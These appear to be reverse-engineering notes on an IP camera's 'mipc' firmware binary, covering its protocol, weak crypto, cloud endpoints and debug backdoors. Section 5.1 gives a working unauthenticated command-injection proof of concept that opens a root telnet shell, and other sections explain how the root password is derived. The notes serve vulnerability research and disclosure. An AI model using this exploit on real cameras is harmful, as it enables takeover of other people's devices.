# `mipc` Reverse Engineering — Full Notes

**Binary:** `/project/platforms/sys/bin/mipc` (local copy kept outside this repository)
**Size:** 6,189,304 B · **SHA-256:** `1f14681a7dae9daace193b879727a27f15efa98465c82e96dcf209e340492c6f`
**Format:** ELF 32-bit ARM (EABI, uClibc), `ET_EXEC`, entry `0x133b0`, **no debug symbols** (only `.dynsym`: 875 exported symbols)
**Build:** `DT_RPATH` = `/root/mining/workspace/A-IPC_v5.3.3/project/src/frameworks/../platforms/fh8632-linux-armv6/lib`
**Libraries:** `libsensor_proxy.so`, `libmhal.so`, `libpthread.so.0`, `libc.so.0`, `libm.so.0`, `libdl.so.0`, `librt.so.0`, `libgcc_s.so.1`

---

## 1. Architecture: a single multi-purpose binary

`mipc` is a *multi-call binary*. The whole system runs from the same executable:

| Process | cmdline | Role |
|---|---|---|
| `mipc cdm -cont-conf …/container.conf.cdm` | PID 1306 | Container daemon: loads components |
| `mipc` | PID 1614 | Main app (34 threads = components) |
| `mipc_tool …` (symlink `mipc_tool -> mipc`) | several | Utilities: `-cmd wd`, `-cmd debug`, `-cmd pass`, `-cmd mtd`… |

Main process threads (components): `cgw_http_thread` (HTTP :80), `cgw_binnet_thread`, `cgw_down_thread`, `ccm_video_thread`, `ccm_audio_thread`, `ccm_watchdog_thread`, `ccm_log_thread`, `ccm_replay_thread`, `ccm_ealf_thread`, `ccm_cdm_comm_thread`, `ccm_sh_msg_thread`, `cm_*_runner_*`, `frtsp_thread_full`, `frtmp_thread_fast`, `mmbc_thread_round`, `mec_aud_play_round`, `sample_isp_proc`, `mhal_fh8632_hd_*`, `monvif_schedule`, `speaker_shedule`, `comp_thread_round` ×5.

Sections: `.text` 0x484034 B (0x133b0–0x4973e4), `.rodata` 0xedf7f B (0x4973f8–0x585377), `.data` 0x6ab8 B, `.bss` 0x18038 B.

---

## 2. Protocol and message catalog

- **Transport:** HTTP `GET /ccm/<type>.js?hfrom_handle=N&d<field>=<value>…` (also `/cacs/…`).
- **Response:** `message({type:"<type>_ack",from:542113792,from_handle:N,to_handle:M,data:{…}});`
- **Encoding:** `obj_2_url` (arrays use `__x_countz_`, fields are prefixed with `d`), JSON-like responses without quoted keys.
- **Catalog extracted:** **2,089 message names** (full list kept with the analysis, not included here)

| Prefix | Count | Component |
|---|---|---|
| `ccm_` | 1562 | Camera (CCM) |
| `cdm_` | 140 | Container daemon |
| `ccms_` | 84 | Cloud server |
| `mec_` | 45 | Media/encoder |
| `macs_` | 44 | Auth/accounts (cacs) |
| `cacs_` | 43 | Access control |
| `mhal_` | 38 | HAL |
| `frtmp_` | 32 | RTMP |
| `cboss_` | 28 | Boss/management |
| `frtsp_` | 23 | RTSP |
| `csmc_` | 20 | Storage/media |
| `mlic_` | 11 | Licensing |
| `mmbc_` | 11 | Multicast/broadcast |
| `mipcgw_` | 8 | P2P gateway |

**Unauthenticated surface** (tested live):

| Message | Result without a session |
|---|---|
| `ccm_info_get` | ✅ `{type:"IPC", sn:"YOUR_DEVICE_SN", nick:"Camera-hca", ver:"v5.3.3.2112111816", spv:"v1"}` |
| `ccm_segs_get` | ✅ `{segs2:""}` |
| `ccm_ipcs_get` | ✅ `{}` |
| `ccm_notify` | ✅ `{}` |
| `ccm_debug_m` + `dmethod=update_wireless` | ✅ **root RCE** (see §5) |
| other `ccm_*` | `InvalidSession` or `unsupport` |

---

## 3. Cryptography

| Element | Value / algorithm |
|---|---|
| **DH** | prime `791658605174853458830696113306796803` (~120 bits), generator `5`; `share_key = (key_b2a)^priv mod p` |
| **nid** | `base64Y(0x20+len(md5) ‖ md5(seq‖lid‖share_key) ‖ seq‖lid)` (alphabet `A-Za-z0-9_.-`) |
| **Login** | `DES-CBC(key = md5(share_key)[:8], IV = 0)` over `md5(password)` (16 B) → hex |
| **Password storage** | raw `md5(pass)` (16 B) in `dps/cacs` (`61646d696e02` record, `61646d696e03` = guest) |
| **`mpass_calc`** | `keyed(x) = b64_ALPHA(md5(x) XOR {d6,f3,ac,35})`; `pass = md5_hex(devid + ctx + keyed(mp) + keyed(up))`; `prompt = devid@ctx@m@u` |
| **`mpass` alphabet** | `ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_.-` (62=`_`, 63=`.`) |
| **`mpass` XOR key** | `0x35acf3d6` (LE → `d6 f3 ac 35`), at offset `0x2e33f4` |
| **RSA (firmware signature)** | 2048-bit public key, `e=65537` (symbols `public_rsa_der`, `public_rsa_length`) |
| **base64 alphabets** | standard `+/=`, mipc variant `_.-`, no padding `+/` |
| **MD5** | `mbedtls_md5_*` (exported) + `FUN_00388140` (md5) / `FUN_00388284` (md5-hex) / `FUN_00376424` (`basex_encode`) |

**Password policy:** MIPC forces setting a new admin password during initial setup, so
a commissioned device has no usable factory-default credential. Only the MD5 is stored.

**RSA public key (signature):**

```
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAuI5L0eKa7mqIkRZXI+Gk
q9fLggmohvlY3SE4U9QRMGtcVIl8vnzWhLTJHkMXBPGQ1WVdvPC+aFzDVnT7sSum
Ctnpvq2MWHa5U6c/bv9s0HTG5Pcarqv6aPJHF2odTmhcbYF8tcKEzxv2dFZqBfiA
MqyptYs2FSO60B2RcJSX4VHnp6qkEh6ys/orDJUVlTB3K+FxDglEUoUnca042OZH
BZtenl6Qd4f2f1QmQKH3PmvCH5NTfR3LjNOX1bEiG/G1uYjVKd09YPg7stganELt
c/G5C9RmEYF9vCgLiEw78W2fAmjQ9CZk8HrzHS0JcC9vVFl4qU0W+tFlLTgr6wvu
FwIDAQAB
-----END PUBLIC KEY-----
```

---

## 4. Endpoints and cloud

**App servers (`/mnt/mtd/ipc_data/server.json`):**

| Service | Endpoint |
|---|---|
| mipcgw (binnet P2P) | `52.53.41.7:7001`, `209.133.212.170:7001`, `149.202.201.87:7001`, `119.23.57.95:7001`, `s0..s3.mipcgw.com:7001` |
| signal | `http://51.79.21.59:4080/ccm`, `binnet://51.79.21.59:4001` |
| debug | `telnet://51.79.21.59:4024` |
| license | `binnet://47.112.212.108:12761` |
| ping / ntp | `51.79.21.59` / `162.159.200.123` |

**Other (binary strings / configs):**

- `log.mipcm.com` (`/ccms/ccms_log_req/…`), `cpns.mipcm.com`, `js11.mipcm.com:10080` / `:12180`
- `54.157.82.107`, `10.1.0.10:9090`, `192.168.187.254`, `192.168.188.100/253/254`, `192.168.37.191`
- `http_mipcgw.json`: `52.53.41.7:7080`, `209.133.212.170:7080`, `149.202.201.87:7080`, `119.23.57.95:7080`, `s0..s3.mipcgw.com:7080`
- `trace_key` in `cgw.conf`: `mining@24a8`

---

## 5. Backdoors and debug surface

### 5.1 `ccm_debug_m` — methods (all require a password **except `update_wireless`**)

`dump`, `record_dump`, `mmq_dump`, `p2p_dump`, `smss_dump`, `mem_debug`, `soft_light_log_on/off`, `aec_lw_start/stop`, `aec_rw_start/stop`, `iperf_on/off`, `sensor_reset`, `sensor_reset_sw`, `dead_lock`, `speed_statistic_push_enable`, `lose_test`, `signal_kickoff`, `telnet_on`, `telnet_off`, `fps`, **`update_wireless`**.

- `telnet_on/off` → `dev_telnet.sh -m on/off` → `telnetd -p 9527` (flag `/mnt/mtd/flag_debug_telnet`).
- `dump` → `/tmp/log_debug/ccm.dump.log`; `record_dump` → `/tmp/log_debug/mdebug.dump.log`.
- **`update_wireless`** (15 characters) runs **before** checking `nid`/password:

```c
system("> /mnt/mtd/wireless_cfg");
for (i = 0; i < args_count; i++) {
    sprintf(buf, "echo %s >> /mnt/mtd/wireless_cfg", args[i]);  // buf ≈ 28 B
    system(buf);
}
```

**PoC (no authentication):**

```sh
curl "http://192.168.1.100/ccm/ccm_debug_m.js?hfrom_handle=1\
&dpassword=x&dmethod=update_wireless&dargs__x_countz_=1\
&dargs=%3Btelnetd%20-p%209527%20-l%20%2Fbin%2Fsh%3B%23"
# → {iresult:0}  and root shell on :9527
```

**Extra bug:** `sprintf` overflows the ~28 B buffer → corrupts the `comp_thread_routine` stack → crash → watchdog reboots the camera (~1–2 min). One-shot RCE.

### 5.2 Debug UDP server (`mipc_tool -cmd debug -server 1`)

- Listens on **UDP 9527** (`netstat`: `udp 0.0.0.0:9527`).
- Accepts JSON `{pass:"…", method:"telnet_on|telnet_off"}`.
- Compares `pass` with the contents of `/tmp/pass.debug` (boot-time root password).
- `telnet_on/off` executes `dev_telnet.sh -m on/off`.
- Implementation: `FUN_001f4b40` (`debug` command), dispatcher `FUN_001f7aec`.

### 5.3 `mipc_tool` — commands (35)

`crc32`, `crc8`, `pack_img_build`, `pack_bin_build`, `pack_img_apply`, `sign_verify`, `pass`, `cmp`, `httpclient`, `debug`, `nid`, `aac`, `disk`, `mtd`, `json_parse`, `read_cfg`, `sn`, `mvars`, `sh_msg`, `gpio_set`, `gpio_get`, `1375`, `mboard_pin_set`, `mboard_pin_get`, `mboard_name_get`, `mboard_name_set`, `wd`, `uart`, `4g`, `wfc2`, `tz`, `configure`, `voice`, `mboard_merge`.

Relevant usage examples:

```
mipc_tool -cmd pass -devid devid -refer refer -sp server_path -up user_path -plain plain -dst dst
mipc_tool -cmd debug -server 0/1 -ip ip -port port -file path
mipc_tool -cmd wd [-len len]              # feed the watchdog
mipc_tool -cmd mtd -check <device> -debug xxx.txt
mipc_tool -cmd pack_img_apply -pack pack_path
mipc_tool -cmd sign_verify -src src_file -sign sign_file
mipc_tool -cmd json_parse -file filename -key key
mipc_tool -cmd read_cfg [-field xxx] [-cfg_file xxx] [-out_file xxx]
mipc_tool -cmd mvars [-mod set|get] [-name name] [-value value]
mipc_tool -cmd uart -mod write|read -name uart_name -baud baud_rate
mipc_tool -cmd 4g -ppp on|off|status -at [AT command]
```

### 5.4 Debug flags (118 paths)

`/mnt/mtd/flag_debug_telnet`, `flag_debug_dev_start`, `flag_debug_dev_watch`, `flag_debug_uart`, `flag_debug_testmode`, `flag_debug_new_upgrade`, `flag_debug_factory_conf`, `flag_debug_format`, `flag_debug_record_off`, `flag_debug_bridge_ap_mode`, `flag_debug_cdm_no_eth0/ra0/wwan0`, `flag_debug_push_log`, `flag_debug_system_log`, `flag_debug_reactive`, `flag_debug_disable_monitor`, `flag_debug_bitrate_test`, `flag_debug_stop_4g_fsm`, `flag_debug_imgver`, `flag_net_log_on`, `flag_system_log_on`, `flag_hack_green_on_eth0`, `flag_baseline_upgrade`, `flag_need_monitor_first_online`, `flag_select_resolution`, `flag_sensor_fail_debug`, `flag_debug_dev_init_no_verify` (used during this research), …

### 5.5 Debug passwords in configs

- `20.50.00.00.ccm.conf` → `<debug_password>debug_ccm</debug_password>`
- `00.00.00.00.cgw.conf` → `<debug_password>debug_gw</debug_password>`
- (neither is accepted by `ccm_debug_m`; the real password is the session's `mpass_calc`)

---

## 6. Key functions (addresses)

| Function | Address | What it does |
|---|---|---|
| `mpass_calc` | `0x2eade8` | Builds prompt + root/debug password |
| `ccm_set_debug_passwd` | `0x122bcc` | Writes prompt/pass to `cm+0x1de0/+0x1de8`, runs `dev_passwd.sh` |
| `ccm_debug_m` | `0x61984` | `ccm_debug_m` handler (includes `update_wireless` → RCE) |
| `ccm_set_passwd` | `0x142e34` | Password change (calls `ccm_set_debug_passwd`) |
| `macs_check_pass` | `0x36c9b8` | Login password verification |
| `ccm_upgrade_check_pack` | `0x13be3c` | Validates `ipc_pack` and runs `decompress_upgrade_init.sh` |
| `ccm_thread_routine_upgrade_pack_img_apply` | `0x13e1a4` | Applies the pack (several `system()` calls) |
| `basex_encode` | `0x376424` | base64/base32/hex encoder (tables in `.data`) |
| `md5` / `md5_hex` | `0x388140` / `0x388284` | MD5 and MD5-hex |
| `mipc_tool` dispatcher | `0x1f7aec` | `-cmd` → handler (table at `0x1f82a0`) |
| `mipc_tool debug` | `0x1f4b40` | UDP server `{pass,method}` |
| `mipc_tool pass` | `0x1f5768` | `-cmd pass` (writes `/tmp/prompt.debug` and `/tmp/pass.debug`) |
| `system` (PLT) | `0x43b7e8` | 80+ calls; see the analysis logs |

**Relevant `system()` calls** (possible injections): `ccm_debug_m` (`0x62370`, `0x62404`), `ccm_set_debug_passwd` (`0x122c70`), `ccm_upgrade_check_pack` (`0x13c894`), `upgrade_pack_img_apply` (`0x13e2b4/0x13e2cc`), `mipc_tool pass` (`0x1f5924/0x1f5940`), `mipc_tool debug` (`0x1f4b40`), and ~70 more.

---

## 7. Vulnerabilities / weaknesses

| # | Finding | Detail |
|---|---|---|
| V1 | **Unauthenticated root RCE** | `ccm_debug_m` + `update_wireless` → `system("echo %s >> …")` with `args[i]` (CWE-78/CWE-306) |
| V2 | **Stack overflow** | `sprintf` into a ~28 B buffer → crash + watchdog reboot (CWE-121) |
| V3 | **Unauthenticated info disclosure** | `ccm_info_get` (SN, nick, version), `ccm_segs_get`, `ccm_ipcs_get`, `ccm_notify` |
| V4 | **Weak crypto** | ~120-bit DH, DES-CBC with `key=md5(share_key)[:8]` and IV=0, unsalted MD5 passwords |
| V5 | **Deterministic root password** | `mpass_calc(devid, ctx, mp, up)`; reproducible if the account hashes are known |
| V6 | **Debug telnet 9527** | Enabled by `/mnt/mtd/flag_debug_telnet`; root login with the boot-time password |
| V7 | **UDP server 9527** | `{pass,method}`; `pass` = boot-time root password (`/tmp/pass.debug`) |
| V8 | **Unverified `dev_init.sh`** | With `/mnt/mtd/flag_debug_dev_init_no_verify`, `rc.devup` runs the flashed script as-is |
| V9 | **Firmware signature** | RSA-2048 verification with an embedded public key (private key held by the vendor) |

---

## 8. Files and paths of interest

| Path | Content |
|---|---|
| `/tmp/pass.debug` | boot-time root password (32 hex) |
| `/tmp/prompt.debug` | `sn@ctx@m@u` |
| `/mnt/mtd/ipc_data/pass.mp`, `pass.up` | values derived from account passwords |
| `/mnt/mtd/ipc_data/dps/cacs/61646d696e02` | `cacs_user_info` record (includes `md5(admin)`) |
| `/mnt/mtd/ipc_data/dps/cacs/61646d696e03` | `md5(guest)` |
| `/mnt/mtd/ipc_data/server.json`, `http_mipcgw.json` | cloud endpoints |
| `/mnt/mtd/ipc_data/wpa_psk_file`, `/etc/wpa_supplicant.conf` | Wi-Fi credentials (`YOUR_WIFI_SSID` / `YOUR_WIFI_PASSWORD`) |
| `/mnt/mtd/flag_debug_*` | debug flags (118) |
| `/mnt/mtd/versions/project_00000001/` | current project (`project.squashfs.bin`, `dev_data/`) |
| `/project/apps/app/ipc/data/sh/*.sh` | boot scripts (`dev_start.sh`, `dev_passwd.sh`, `dev_telnet.sh`, …) |
| `/etc/version_env` | boot environment (paths, `_DI_E_*`, `_DP_M_*` hooks) |

---

## 9. Artifacts produced by this analysis (not included)

| File | Content |
|---|---|
| `mipc_strings_all.txt` | 21,462 strings with offsets |
| `messages.txt` | 2,089 message types |
| `urls.txt`, `ips.txt`, `domains.txt` | endpoints |
| `flags.txt` | 118 flags |
| `paths.txt` | 314 paths |
| `shell_cmds.txt` | 88 shell commands |
| `debug_strings.txt` | 388 debug/password strings |
| `public_key.pem` | RSA signature public key |
| `callers_system.txt` | `system()`/`popen()`/`exec*()` callers |
| `dec_*.txt` | decompilations (mpass, ccm_debug_m, debug server, upgrade, etc.) |
| `res_cmds.txt` | `mipc_tool` command table |

Core PoCs are in `tools/`; the full analysis scripts are kept privately.
